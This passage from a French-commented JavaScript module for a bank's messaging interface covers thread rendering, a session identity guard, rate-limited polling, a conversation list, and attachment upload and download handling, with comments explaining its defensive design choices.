        if (!ajoutes) return 0;

        if (desordre) {
          ordre.sort(comparer);
          rendreTout(false);
        } else {
          /* Les bulles neuves peuvent déjà être couvertes par la dernière
             relève connue (message envoyé pendant que l'autre lisait). */
          appliquerLu();
        }

        /* Auto-défilement : on descend si le lecteur était DÉJÀ en bas, ou
           s'il vient lui-même d'écrire. S'il était remonté dans l'historique,
           on ne lui arrache pas sa place — on lui propose de descendre. */
        if (premiereFournee || colle || deMoi) {
          defilerEnBas(!premiereFournee);
          masquerNeuf();
        } else {
          neuf.hidden = false;
        }

        /* On arme l'annonce APRÈS le premier rendu : l'historique n'est pas lu
           d'un bloc, les messages suivants le sont. */
        if (!arme) {
          arme = true;
          window.setTimeout(function () { fil.setAttribute("aria-live", "polite"); }, 400);
        }
        return ajoutes;
      },

      /**
       * Bulle provisoire, affichée pendant l'envoi. Renvoie une fonction qui
       * la retire — le message réel prendra sa place quand le serveur répond.
       * Sans elle, le client tape, clique, et son texte disparaît sans trace
       * pendant la seconde que dure l'aller-retour.
       */
      enAttente: function (texte, nomPiece) {
        nettoyerPlaceholder();
        var provisoire = {
          texte: texte,
          camp: "moi",
          date: new Date().toISOString(),
          enCours: true,
          /* La pièce est déjà nommée à l'écran pendant l'envoi : sans cela,
             joindre un fichier de 4 Mo ne montre RIEN pendant tout le
             téléversement, et l'utilisateur reclique. `disponible: true` :
             elle n'est pas encore partie, elle n'a évidemment pas été effacée.
             Le bouton reste inerte (aucun surPiece n'est câblé sur une bulle
             provisoire : le message n'a pas encore d'identifiant). */
          piece: nomPiece ? { nom: String(nomPiece), type: null, octets: 0, disponible: true } : null,
        };
        var jour = cleJour(provisoire.date);
        if (jour && jour !== dernierJour) {
          pile.appendChild(separateurJour(provisoire.date));
          dernierJour = jour;
        }
        var node = bulle(provisoire, null);
        pile.appendChild(node);
        defilerEnBas(true);
        masquerNeuf();
        return function () {
          if (node.parentNode) node.parentNode.removeChild(node);
        };
      },

      /** Message d'accueil quand la conversation n'a encore rien. */
      montrerVide: function (titre, texte, nomIcone) {
        vider(pile);
        vues = Object.create(null);
        ordre = [];
        dernierJour = null;
        dernierPose = null;
        placeholder = true;
        masquerNeuf();

        var bloc = el("div", "ek-fil-vide");
        var rond = el("span", "ek-fil-vide-icone");
        var svg = icone(nomIcone || "mail", 26);
        if (svg) rond.appendChild(svg);
        bloc.appendChild(rond);
        bloc.appendChild(el("h3", null, titre));
        /* data-aide="non" : ce texte n'est pas une explication à replier, il
           EST l'écran. Replié derrière un « ? », l'état vide serait muet. */
        var p = el("p", null, texte);
        p.setAttribute("data-aide", "non");
        bloc.appendChild(p);
        pile.appendChild(bloc);
      },

      /** Ligne d'attente pendant le premier chargement. */
      montrerChargement: function (texte) {
        vider(pile);
        dernierPose = null;
        placeholder = true;
        var p = el("p", "empty", texte || "Chargement de la conversation…");
        p.setAttribute("data-aide", "non");
        pile.appendChild(p);
      },

      /** Échec de chargement : un vrai message, pas un écran blanc. */
      montrerErreur: function (texte) {
        vider(pile);
        vues = Object.create(null);
        ordre = [];
        dernierJour = null;
        dernierPose = null;
        placeholder = true;
        var bloc = el("div", "msg error", texte || "Conversation indisponible.");
        bloc.setAttribute("role", "alert");
        pile.appendChild(bloc);
      },

      /**
       * Insère des messages PLUS ANCIENS que ceux déjà affichés
       * (bouton « charger les plus anciens », curseur ?avant=<seq>).
       * La place de lecture est conservée : le message que le lecteur avait
       * sous les yeux reste au même endroit de l'écran.
       * @returns {number} nombre de messages réellement insérés
       */
      ajouterAvant: function (bruts) {
        var liste = extraireListe(bruts);
        if (!liste.length) return 0;

        var inseres = 0;
        for (var i = 0; i < liste.length; i++) {
          var m = normaliser(liste[i], monCote);
          if (!m || vues[m.cle]) continue;
          vues[m.cle] = true;
          ordre.push(m);
          inseres += 1;
        }
        if (!inseres) return 0;

        ordre.sort(comparer);
        rendreTout(true);
        return inseres;
      },

      /**
       * Donne son vrai nom à l'interlocuteur.
       *
       * Le back-office ouvre parfois un fil AVANT de connaître le nom du
       * titulaire (lien profond ?client=<uuid> venu d'une fiche) : les
       * premières bulles portent alors l'étiquette générique « Client ». Cette
       * fonction la remplace dès que le serveur a répondu, sur les bulles déjà
       * posées comme sur les suivantes.
       *
       * Seules les étiquettes DÉDUITES sont touchées : un message signé d'un
       * conseiller garde le nom que le serveur a figé à l'envoi.
       */
      renommerEux: function (nom) {
        var propre = typeof nom === "string" ? nom.trim() : "";
        if (!propre || propre === libelleEux) return;
        libelleEux = propre;
        fil.setAttribute("aria-label", "Conversation avec " + propre);

        var bulles = pile.querySelectorAll(".ek-bulle--eux");
        for (var i = 0; i < bulles.length; i++) {
          var etiquette = bulles[i].querySelector('.ek-bulle-auteur[data-auteur-deduit="1"]');
          if (!etiquette) continue;
          etiquette.textContent = propre;
          var h = bulles[i].querySelector(".ek-bulle-heure");
          bulles[i].setAttribute("aria-label", propre + (h && h.title ? ", " + h.title : ""));
        }
      },

      /** Nombre de messages actuellement affichés. */
      taille: function () { return ordre.length; },

      /**
       * Curseur du sondage incrémental : le PLUS GRAND numéro d'ordre affiché,
       * à passer en `?apres=`. C'est lui qui rend la requête de rafraîchissement
       * quasi vide — le serveur tape l'index (conversationId, seq) et ne rend
       * que ce qui a changé, c'est-à-dire le plus souvent rien.
       *
       * On prend le MAXIMUM et non le dernier de la liste : un redessin ou un
       * message arrivé dans le désordre ne doit jamais faire reculer le
       * curseur, ce qui rejouerait des messages déjà affichés à chaque tour.
       *
       * @returns {number|null} entier, ou null si le fil est vide
       */
      curseur: function () {
        var max = null;
        for (var i = 0; i < ordre.length; i++) {
          var s = ordre[i].seq;
          if (s === null || s === undefined) continue;
          if (max === null || s > max) max = s;
        }
        return max;
      },

      /** Plus PETIT numéro d'ordre affiché, à passer en `?avant=`. */
      curseurAmont: function () {
        var min = null;
        for (var i = 0; i < ordre.length; i++) {
          var s = ordre[i].seq;
          if (s === null || s === undefined) continue;
          if (min === null || s < min) min = s;
        }
        return min;
      },

      defilerEnBas: defilerEnBas,
    };
  }

  /* ==========================================================================
     5. GARDE D'IDENTITÉ — À QUI APPARTIENT LE FIL DÉJÀ AFFICHÉ ?
     --------------------------------------------------------------------------
     Le serveur ne sert QUE le fil du porteur du jeton : il ne mélange rien.
     L'écran, lui, le peut — et c'est ce qui a été mesuré.

     Le jeton vit dans localStorage, qui est PARTAGÉ par tous les onglets de
     l'origine. Qu'une deuxième personne se connecte dans un autre onglet, et le
     jeton est remplacé SOUS la page déjà ouverte. Le sondage suivant part alors
     avec la nouvelle identité, reçoit le fil du nouveau titulaire — parfaitement
     cloisonné côté serveur — et le VERSE dans le fil de l'ancien, déjà rendu.
     Les deux correspondances se retrouvent mêlées sous un seul en-tête.

     Le garde-fou de client-app/app.js ne peut rien ici : il efface la session
     sur un 401, or le jeton substitué est parfaitement VALIDE — simplement
     celui de quelqu'un d'autre. Il n'y a pas d'erreur à intercepter.

     D'où cette garde. Elle fige l'identité au chargement et la revérifie
       · AVANT chaque tour de sondage (c'est ce qui rattrape une substitution
         faite dans le MÊME onglet, que l'événement `storage` n'annonce pas) ;
       · AVANT toute insertion de messages dans le fil (le point de non-retour :
         une fois la bulle posée, elle est lue) ;
       · IMMÉDIATEMENT sur l'événement `storage`, qui signale l'écriture faite
         par un AUTRE onglet — même signal que shared/session-lien.js.

     L'identité est le `sub` du jeton, pas le profil mémorisé : c'est ce que le
     serveur lit pour choisir le fil, et il NE CHANGE PAS quand le client change
     son mot de passe (seul `tv` bouge). Comparer les jetons entiers ferait
     recharger la page à chaque renouvellement légitime.
     ========================================================================== */

  /** Charge utile d'un JWT. AUCUNE vérification : le serveur reste seul juge.
   *  On ne lit ici qu'un identifiant, et seulement pour le COMPARER à lui-même. */
  function chargeJeton(jeton) {
    if (typeof jeton !== "string") return null;
    var morceaux = jeton.split(".");
    if (morceaux.length < 2) return null;
    try {
      var b64 = morceaux[1].replace(/-/g, "+").replace(/_/g, "/");
      while (b64.length % 4) b64 += "=";
      return JSON.parse(window.atob(b64));
    } catch (e) {
      return null;
    }
  }

  /** Identité du porteur actuellement en stock, ou null si la session est partie. */
  function identiteStockee(cleJeton, cleProfil) {
    var jeton = null;
    try { jeton = window.localStorage.getItem(cleJeton); } catch (e) { return null; }
    /* Un navigateur ayant subi l'ancien bug porte la chaîne "undefined" :
       même traitement que getToken() de client-app/app.js. */
    if (!jeton || jeton === "undefined" || jeton === "null") return null;

    var charge = chargeJeton(jeton);
    if (charge && charge.sub) return String(charge.sub);

    /* Repli : jeton illisible (forme inattendue). Le profil mémorisé est écrit
       par le même setSession() que le jeton, il change donc en même temps. */
    if (cleProfil) {
      try {
        var profil = JSON.parse(window.localStorage.getItem(cleProfil) || "null");
        if (profil && profil.id) return String(profil.id);
      } catch (e) { /* profil illisible : on retombe sur le jeton brut */ }
    }
    return "jeton:" + jeton;
  }

  /**
   * Fige l'identité courante et signale toute substitution.
   *
   * @param {Object} options
   *        cleJeton    clé localStorage du jeton (ek_client_token / ek_admin_token)
   *        cleProfil   clé du profil mémorisé, pour le repli (facultatif)
   *        lire        remplace entièrement la lecture ci-dessus (facultatif)
   *        surRupture  action quand l'identité a changé. Par défaut : recharger
   *                    la page — le fil se reconstruit alors PROPREMENT sous la
   *                    nouvelle session, ce que la mesure a confirmé.
   */
  function creerGardeIdentite(options) {
    var opt = options || {};
    var cleJeton = opt.cleJeton || null;
    var cleProfil = opt.cleProfil || null;
    var lire = typeof opt.lire === "function"
      ? opt.lire
      : function () { return identiteStockee(cleJeton, cleProfil); };

    var reference = lire();
    var rompue = false;
    var surRupture = typeof opt.surRupture === "function"
      ? opt.surRupture
      : function () { window.location.reload(); };

    function rompre() {
      if (rompue) return;
      rompue = true;
      /* Une seule fois : sans ce verrou, le sondage ET l'écouteur `storage`
         déclencheraient deux rechargements concurrents. */
      try { surRupture(); } catch (e) { /* rien à sauver : la page s'en va */ }
    }

    /** true tant que le fil affiché appartient bien au porteur du jeton. */
    function intacte() {
      if (rompue) return false;
      if (lire() === reference) return true;
      rompre();
      return false;
    }

    /* Écriture faite par un AUTRE onglet. Ne se déclenche jamais dans l'onglet
       qui écrit : la vérification au tour de sondage reste indispensable. */
    if (cleJeton) {
      window.addEventListener("storage", function (ev) {
        if (ev.key && ev.key !== cleJeton && ev.key !== cleProfil) return;
        intacte();
      });
    }

    return {
      intacte: intacte,
      /** Identité figée, pour un journal ou un test. */
      reference: function () { return reference; },
      /** Réaligne la garde après un changement de session VOULU par la page. */
      resynchroniser: function () { reference = lire(); rompue = false; },
    };
  }

  /* ==========================================================================
     6. SONDAGE — le budget de requêtes est une contrainte, pas un détail
     --------------------------------------------------------------------------
     backend/src/server.ts (hook onRoute) impose 300 requêtes/minute PAR IP sur
     tout /api/. Ce plafond est ÉCRASÉ à l'enregistrement : une route de
     messagerie ne peut pas s'en donner un autre. Un sondage à 2 s, c'est
     30 req/min par onglet — dix onglets ouverts et le client ne peut plus
     consulter son solde (429) parce qu'il a laissé sa messagerie ouverte.

     Ce qu'on fait donc, et qui tient dans le budget :
       · onglet VISIBLE et conversation active  → 10 s, soit 6 req/min ;
       · onglet EN ARRIÈRE-PLAN                 → sondage ARRÊTÉ, 0 req/min,
         avec un rattrapage immédiat au retour (visibilitychange) ;
       · plus d'échange depuis 5 min            → 30 s, soit 2 req/min ;
       · 429 reçu                               → traité comme « rien de neuf »,
         jamais comme une erreur, et on ralentit au lieu d'insister.

     Un client réellement en train de discuter coûte 6 req/min : 2 % du budget.
     Trois onglets : 6 %. Dix onglets : 20 %, il reste 240 req/min pour le
     reste de l'espace client.
     ========================================================================== */

  function creerSondage(options) {
    var opt = options || {};
    var rapide = opt.intervalle || 10000;
    var lent = opt.intervalleLent || 30000;
    var seuilInactivite = opt.seuilInactivite || 5 * 60 * 1000;
    var tache = opt.tache;                 // function(): Promise
    if (typeof tache !== "function") throw new Error("creerSondage: tache manquante");
    /* Garde d'identité (§5). Facultative pour un sondage qui n'affiche aucune
       donnée nominative ; OBLIGATOIRE dès qu'un fil est rendu à l'écran. */
    var garde = opt.garde && typeof opt.garde.intacte === "function" ? opt.garde : null;

    var minuteur = null;
    var enCours = false;
    var actif = false;
    var dernierEchange = Date.now();
    var penalite = 0;                       // ms ajoutés après un échec / un 429

    function delai() {
      var base = Date.now() - dernierEchange > seuilInactivite ? lent : rapide;
      return base + penalite;
    }

    function planifier() {
      if (!actif) return;
      if (minuteur) window.clearTimeout(minuteur);
      /* Onglet caché : on ne planifie RIEN. Le rattrapage se fait au retour. */
      if (document.hidden) return;
      minuteur = window.setTimeout(executer, delai());
    }

    function executer() {
      if (!actif || enCours || document.hidden) { planifier(); return; }
      /* LA SESSION A-T-ELLE CHANGÉ SOUS LA PAGE ? Vérifié AVANT de partir : un
         tour lancé sous une autre identité ramènerait le fil d'un autre
         titulaire dans celui qui est déjà affiché. On s'arrête net — intacte()
         a déjà déclenché le rechargement. */
      if (garde && !garde.intacte()) {
        actif = false;
        if (minuteur) { window.clearTimeout(minuteur); minuteur = null; }
        return;
      }
      enCours = true;
      var fin = function () { enCours = false; planifier(); };
      var p;
      try { p = tache(); } catch (e) { penalite = Math.min(penalite + 5000, 30000); fin(); return; }
      if (!p || typeof p.then !== "function") { fin(); return; }
      p.then(function (nouveaux) {
        penalite = 0;
        if (nouveaux) dernierEchange = Date.now();
        fin();
      }, function (err) {
        /* 429 = « tu sondes trop vite », pas « la messagerie est cassée ».
           On ralentit en silence : afficher une erreur ici apprendrait au
           client à se méfier d'un écran qui fonctionne. */
        var m = err && err.message ? String(err.message) : "";
        penalite = m.indexOf("429") >= 0 ? Math.min(penalite + 15000, 60000)
                                         : Math.min(penalite + 5000, 30000);
        fin();
      });
    }

    function surVisibilite() {
      if (!actif) return;
      if (document.hidden) {
        if (minuteur) { window.clearTimeout(minuteur); minuteur = null; }
        return;
      }
      /* Retour sur l'onglet : rattrapage IMMÉDIAT. C'est ce qui permet de
         mettre le sondage à zéro en arrière-plan sans que le client trouve un
         fil périmé en revenant. */
      penalite = 0;
      executer();
    }

    document.addEventListener("visibilitychange", surVisibilite);

    return {
      demarrer: function () {
        if (actif) return;
        actif = true;
        dernierEchange = Date.now();
        planifier();
      },
      arreter: function () {
        actif = false;
        if (minuteur) { window.clearTimeout(minuteur); minuteur = null; }
      },
      /** À appeler après un envoi : la conversation est vivante, on accélère. */
      reveiller: function () {
        dernierEchange = Date.now();
        penalite = 0;
        planifier();
      },
      /** Force un tour tout de suite (après un envoi, un changement de fil…). */
      maintenant: function () { if (actif) { if (minuteur) window.clearTimeout(minuteur); executer(); } },
    };
  }

  /* ==========================================================================
     7. LISTE DES CONVERSATIONS (back-office)
     Rendue ici pour la même raison que les bulles : le nom du client et
     l'extrait du dernier message sont des données saisies par un utilisateur.
     ========================================================================== */

  /**
   * @param {HTMLElement} ul       liste .ek-conv-liste, vidée à chaque rendu
   * @param {Array} conversations  telles que servies par l'API
   * @param {Object} options
   *        cleDe(conv)     identifiant de la conversation — côté OpenBanking
   *                        c'est `userId` : le back-office désigne un fil par
   *                        le CLIENT, pas par un second identifiant.
   *        selectionne     valeur de cleDe() de la conversation ouverte
   *        lireNom(conv)   nom affiché du titulaire
   *        surChoix(conv)  ouverture
   *        marqueur(conv)  élément facultatif ajouté en fin de première ligne
   *                        (badge « classée », par exemple)
   */
  function rendreConversations(ul, conversations, options) {
    var opt = options || {};
    vider(ul);

    if (!conversations || !conversations.length) {
      var li0 = document.createElement("li");
      var p = el("p", "empty", opt.texteVide || "Aucune conversation.");
      p.setAttribute("data-aide", "non");
      p.style.padding = "var(--ek-sp-5) var(--ek-sp-4)";
      li0.appendChild(p);
      ul.appendChild(li0);
      return;
    }

    conversations.forEach(function (conv) {
      var nom = (opt.lireNom ? opt.lireNom(conv) : conv.client || conv.nom) || "Client";
      var nonLus = Number(conv.nonLus || conv.unread || conv.unreadCount || 0) || 0;
      /* ⚠️ DÉBUT D'UN MESSAGE ÉCRIT PAR UN CLIENT (`apercu`, cf.
         backend/src/routes/messages.ts) : il descend ici en textContent, comme
         le corps des bulles. Aucun chemin de cette fonction n'écrit de HTML. */
      var extrait = conv.apercu || conv.lastMessagePreview || conv.dernierMessage || conv.extrait || "";
      var quand = conv.dernierMessageAt || conv.lastMessageAt || conv.updatedAt || conv.createdAt || null;
      var cle = opt.cleDe ? opt.cleDe(conv) : conv.id;

      var bouton = el("button", "ek-conv" + (nonLus > 0 ? " ek-conv--nonlu" : ""));
      bouton.type = "button";
      if (opt.selectionne !== null && opt.selectionne !== undefined &&
          String(opt.selectionne) === String(cle)) {
        bouton.setAttribute("aria-current", "true");
      }

      bouton.appendChild(el("span", "ek-conv-avatar", initiales(nom)));

      var corps = el("div", "ek-conv-corps");
      var ligne1 = el("div", "ek-conv-ligne1");
      ligne1.appendChild(el("span", "ek-conv-nom", nom));
      var marque = opt.marqueur ? opt.marqueur(conv) : null;
      if (marque) ligne1.appendChild(marque);
      if (quand) {
        var dateNode = el("span", "ek-conv-date", dateCourte(quand));
        dateNode.title = horodatageComplet(quand);
        ligne1.appendChild(dateNode);
      }
      corps.appendChild(ligne1);

      /* L'extrait vient d'un message écrit par le client : textContent. */
      var ligne2 = el("div", "ek-conv-ligne1");
      ligne2.appendChild(el("p", "ek-conv-extrait", extrait || "Aucun message."));
      if (nonLus > 0) {
        var pastille = el("i", "ek-conv-pastille", nonLus > 99 ? "99+" : String(nonLus));
        pastille.setAttribute("aria-hidden", "true");
        ligne2.appendChild(pastille);
      }
      corps.appendChild(ligne2);
      bouton.appendChild(corps);

      /* Le nom accessible dit tout ce que l'œil lit : qui, combien de non-lus,
         et quand — sans que le lecteur d'écran ait à parcourir trois nœuds. */
      bouton.setAttribute(
        "aria-label",
        nom + (nonLus > 0 ? ", " + nonLus + " message" + (nonLus > 1 ? "s" : "") + " non lu" + (nonLus > 1 ? "s" : "") : "") +
        (quand ? ", dernier message le " + horodatageComplet(quand) : "")
      );

      if (opt.surChoix) {
        bouton.addEventListener("click", function () { opt.surChoix(conv); });
      }

      var li = document.createElement("li");
      li.appendChild(bouton);
      ul.appendChild(li);
    });
  }

  /* ==========================================================================
     8. PIÈCES JOINTES — DÉPÔT ET RELECTURE, CÔTÉ ÉCRAN
     --------------------------------------------------------------------------
     Trois fonctions écrites ICI plutôt que dans chacune des deux pages, pour
     la même raison que le reste du fichier : le titulaire et le conseiller
     doivent déposer et relire par le MÊME chemin. Une copie par écran aurait
     divergé, et c'est du côté du back-office que la divergence coûte le plus.

     ⚠️ AUCUNE DE CES FONCTIONS NE FABRIQUE D'URL PORTANT UN JETON. Le fichier
     est servi par une route authentifiée : on passe par fetch + en-tête
     Authorization + blob. Mettre le jeton dans l'URL est exactement ce que ce
     dépôt s'interdit — il l'a déjà payé une fois, un jeton en paramètre s'était
     retrouvé en clair dans les journaux du serveur.
     ========================================================================== */

  /** Réglages par défaut, écrasés par ce que le serveur sert (`piecesJointes`). */
  var PIECE_DEFAUT = {
    maxOctets: 5 * 1024 * 1024,
    extensions: [".pdf", ".jpg", ".jpeg", ".png"],
    types: ["application/pdf", "image/jpeg", "image/png"],
    libelle: "PDF, JPEG ou PNG, 5 Mo au plus",
  };

  /**
   * Bouton « joindre », sélecteur de fichier, dépôt par glisser-déposer, et la
   * pastille qui montre ce qui est sur le point de partir.
   *
   * LE CONTRÔLE D'ÉCRAN N'EST QU'UN CONFORT. Le serveur reste seul juge : il
   * lit les PREMIERS OCTETS du fichier, et lui seul peut dire qu'un
   * « photo.png » est en réalité un exécutable. Ce qui est vérifié ici — la
   * taille et l'extension — évite un aller-retour de 5 Mo pour rien, rien de
   * plus. Ne jamais présenter ce filtre comme une sécurité.
   *
   * @param {Object} options
   *        bouton   <button> qui ouvre le sélecteur
   *        input    <input type="file"> (masqué)
   *        zone     conteneur où s'affiche la pastille du fichier choisi
   *        cible    élément qui accepte le glisser-déposer (facultatif)
   *        surEtat  fonction(texte, type) pour dire un refus (.msg role=status)
   */
  function creerJointure(options) {
    var opt = options || {};
    var input = opt.input;
    var zone = opt.zone;
    if (!input || !zone) return null;

    var reglages = {
      maxOctets: PIECE_DEFAUT.maxOctets,
      extensions: PIECE_DEFAUT.extensions.slice(),
      types: PIECE_DEFAUT.types.slice(),
      libelle: PIECE_DEFAUT.libelle,
    };
    var choisi = null;

    function dire(texte, type) {
      if (typeof opt.surEtat === "function") opt.surEtat(texte, type || "error");
    }

    function extensionOk(nom) {
      var bas = String(nom || "").toLowerCase();
      for (var i = 0; i < reglages.extensions.length; i++) {
        var e = reglages.extensions[i];
        if (bas.slice(-e.length) === e) return true;
      }
      return false;
    }

    function rendre() {
      vider(zone);
      zone.hidden = !choisi;
      if (!choisi) return;

      var pastille = el("div", "ek-jointure");
      var rond = el("span", "ek-jointure-icone");
      var svg = icone("document", 17);
      if (svg) rond.appendChild(svg);
      pastille.appendChild(rond);

      var corps = el("div", "ek-jointure-corps");
      /* ⚠️ NOM CHOISI PAR L'UTILISATEUR : textContent. Il ne sera d'ailleurs
         pas celui qu'affichera la bulle — le serveur recompose le nom avec
         l'extension RÉELLE, celle que les octets prouvent. */
      corps.appendChild(el("span", "ek-jointure-nom", choisi.name));
      corps.appendChild(el("span", "ek-jointure-meta", poids(choisi.size)));
      pastille.appendChild(corps);

      var retirer = el("button", "ek-jointure-retirer");
      retirer.type = "button";
      retirer.setAttribute("aria-label", "Retirer la pièce jointe " + choisi.name);
      var croix = icone("close", 15);
      if (croix) retirer.appendChild(croix);
      else retirer.textContent = "×";
      retirer.addEventListener("click", function () { commandes.vider(); });
      pastille.appendChild(retirer);

      zone.appendChild(pastille);
    }

    function accepter(fichier) {
      if (!fichier) return false;
      if (!fichier.size) {
        dire("Ce fichier est vide.", "error");
        return false;
      }
      if (fichier.size > reglages.maxOctets) {
        dire(
          "Ce fichier pèse " + poids(fichier.size) + " : la limite est de " +
            poids(reglages.maxOctets) + ".",
          "error"
        );
        return false;
      }
      if (!extensionOk(fichier.name)) {
        dire("Formats acceptés : " + reglages.libelle + ".", "error");
        return false;
      }
      choisi = fichier;
      rendre();
      dire("", "info");
      return true;
    }

    input.addEventListener("change", function () {
      var f = input.files && input.files[0];
      if (!accepter(f)) input.value = "";
    });

    if (opt.bouton) {
      opt.bouton.addEventListener("click", function () { input.click(); });
    }

    /* GLISSER-DÉPOSER sur le fil. `dragover` DOIT être annulé, sinon le
       navigateur QUITTE LA PAGE pour ouvrir le fichier — et la messagerie
       disparaît avec le message en cours de rédaction. */
    if (opt.cible) {
      var surligner = function (actif) {
        opt.cible.classList.toggle("est-survol", !!actif);
      };
      opt.cible.addEventListener("dragover", function (e) {
        e.preventDefault();
        surligner(true);
      });
      opt.cible.addEventListener("dragleave", function () { surligner(false); });
      opt.cible.addEventListener("drop", function (e) {
        e.preventDefault();
        surligner(false);
        var f = e.dataTransfer && e.dataTransfer.files && e.dataTransfer.files[0];
        if (f) accepter(f);
      });
    }

    /* Nommé « commandes » et non « api » : ce module ne doit RIEN devoir au
       api() des deux frontends (voir l'en-tête, § AUTONOMIE), et un homonyme
       local invite tôt ou tard à l'appeler par mégarde. */
    var commandes = {
      /** Fichier prêt à partir, ou null. */
      fichier: function () { return choisi; },
      vider: function () {
        choisi = null;
        input.value = "";
        rendre();
      },
      /** Aligne l'écran sur ce que le serveur annonce (`charge.piecesJointes`). */
      configurer: function (servi) {
        if (!servi || typeof servi !== "object") return;
        if (Number(servi.maxOctets) > 0) reglages.maxOctets = Number(servi.maxOctets);
        if (Array.isArray(servi.extensions) && servi.extensions.length) {
          reglages.extensions = servi.extensions.slice();
        }
        if (Array.isArray(servi.types) && servi.types.length) reglages.types = servi.types.slice();
        if (typeof servi.libelle === "string" && servi.libelle) reglages.libelle = servi.libelle;
        input.setAttribute("accept", reglages.extensions.concat(reglages.types).join(","));
      },
      reglages: function () { return reglages; },
    };
    input.setAttribute("accept", reglages.extensions.concat(reglages.types).join(","));
    rendre();
    return commandes;
  }

  /** Message d'erreur lisible tiré d'une réponse JSON (objet zod compris). */
  function messageErreur(data, statut) {
    var brut = data && data.error;
    if (typeof brut === "string" && brut.trim()) return brut;
    if (brut && brut.formErrors && brut.formErrors[0]) return brut.formErrors[0];
    if (statut === 401) return "Session expirée : reconnectez-vous.";
    if (statut === 413) return "Fichier trop volumineux.";
    return "Erreur " + statut;
  }

  /**
   * Envoie un message, AVEC ou SANS pièce jointe.
   *
   * Deux emballages, une seule fonction :
   *  · sans fichier → JSON, exactement ce que faisait api() ;
   *  · avec fichier → multipart, parce que api() sérialise tout corps en JSON
   *    (client-app/app.js) et transformerait le fichier en « {} ».
   *
   * ⚠️ ON NE POSE PAS `Content-Type` À LA MAIN sur le multipart : le
   * navigateur doit écrire lui-même la FRONTIÈRE, qu'il est seul à connaître.
   * Un `Content-Type: multipart/form-data` sans `boundary=` fait échouer
   * l'analyse côté serveur.
   *
   * ⚠️ LE CHAMP `corps` EST AJOUTÉ AVANT LE FICHIER, et ce n'est pas
   * cosmétique : côté serveur, busboy remplit les champs AU FIL de l'analyse
   * et le gestionnaire s'arrête sur la première partie de type fichier. Un
   * `corps` placé après ne serait pas garanti présent.
   */
  function poster(url, options) {
    var opt = options || {};
    var entetes = {};
    /* Audit sécurité : session en cookie HttpOnly. `opt.jeton` est gardé
       pour la rétro-compat des appelants, mais vaut toujours null depuis
       la bascule (getToken() shim). Le cookie part auto en same-origin.
       En revanche la mutation POST a besoin du CSRF double-submit : on
       lit le cookie ek_csrf posé par le serveur et on le renvoie dans
       l'en-tête X-CSRF-Token. */
    if (opt.jeton) entetes.Authorization = "Bearer " + opt.jeton;
    var csrf = (document.cookie || "").match(/(?:^|;\s*)ek_csrf=([^;]+)/);
    if (csrf) entetes["X-CSRF-Token"] = decodeURIComponent(csrf[1]);

    var corpsRequete;
    if (opt.fichier) {
      var fd = new FormData();
      fd.append("corps", String(opt.corps || ""));
      fd.append("file", opt.fichier, opt.fichier.name);
      corpsRequete = fd;
    } else {
      entetes["Content-Type"] = "application/json";
      corpsRequete = JSON.stringify({ corps: String(opt.corps || "") });
    }

    return fetch(url, { method: "POST", headers: entetes, body: corpsRequete }).then(function (res) {
      return res.json().catch(function () { return {}; }).then(function (data) {
        if (!res.ok) throw new Error(messageErreur(data, res.status));
        return data;
      });
    });
  }

  /**
   * Télécharge une pièce jointe servie par une route AUTHENTIFIÉE.
   *
   * Un <a href> ordinaire ne sait pas porter d'en-tête Authorization : on passe
   * donc par fetch, puis on fabrique un lien sur le blob reçu.
   *
   * ⚠️ LE NOM DU FICHIER ÉCRIT SUR LE POSTE VIENT DU SERVEUR
   * (Content-Disposition), JAMAIS du nom affiché dans la bulle. C'est la
   * seconde moitié du correctif audité sur les pièces du dossier : vérifier les
   * octets empêche de STOCKER un exécutable, mais tant que le nom vient du
   * déposant, le fichier arrive dans le dossier « Téléchargements » du
   * conseiller sous l'extension que le client a voulue — et `attachment`,
   * `nosniff` et `sandbox` n'y peuvent rien, ils gouvernent une navigation, pas
   * un a.download. Le repli ci-dessous est une constante du code, pas une
   * donnée d'API.
   */
  function telecharger(url, jeton) {
    return fetch(url, {
      headers: jeton ? { Authorization: "Bearer " + jeton } : {},
      cache: "no-store",
    }).then(function (res) {
      if (!res.ok) {
        return res.json().catch(function () { return {}; }).then(function (data) {
          throw new Error(messageErreur(data, res.status));
        });
      }
      return res.blob().then(function (blob) {
        var entete = res.headers.get("Content-Disposition") || "";
        var trouve = /filename\*?=(?:UTF-8'')?"?([^";]+)"?/i.exec(entete);
        var nom = "piece-jointe";
        if (trouve && trouve[1]) {
          try { nom = decodeURIComponent(trouve[1]); } catch (e) { nom = trouve[1]; }
        }
        var objet = URL.createObjectURL(blob);
        var a = document.createElement("a");
        a.href = objet;
        a.download = nom;
        document.body.appendChild(a);
        a.click();
        document.body.removeChild(a);
        /* Révoqué en différé : Safari lit l'objet APRÈS le clic, le libérer
           tout de suite y produit un fichier vide. */
        window.setTimeout(function () { URL.revokeObjectURL(objet); }, 30000);
        return nom;
      });
    });
  }

  /* ========================================================================== */

  window.EKMessagerie = {
    MAX_CARACTERES: MAX_CARACTERES,
    PIECE_DEFAUT: PIECE_DEFAUT,
    normaliser: normaliser,
    extraireListe: extraireListe,
    creerFil: creerFil,
    creerSondage: creerSondage,
    creerGardeIdentite: creerGardeIdentite,
    creerJointure: creerJointure,
    rendreConversations: rendreConversations,
    autoTaille: autoTaille,
    initiales: initiales,
    heure: heure,
    libelleJour: libelleJour,
    dateCourte: dateCourte,
    horodatageComplet: horodatageComplet,
    poids: poids,
    poster: poster,
    telecharger: telecharger,
  };
})(window, document);
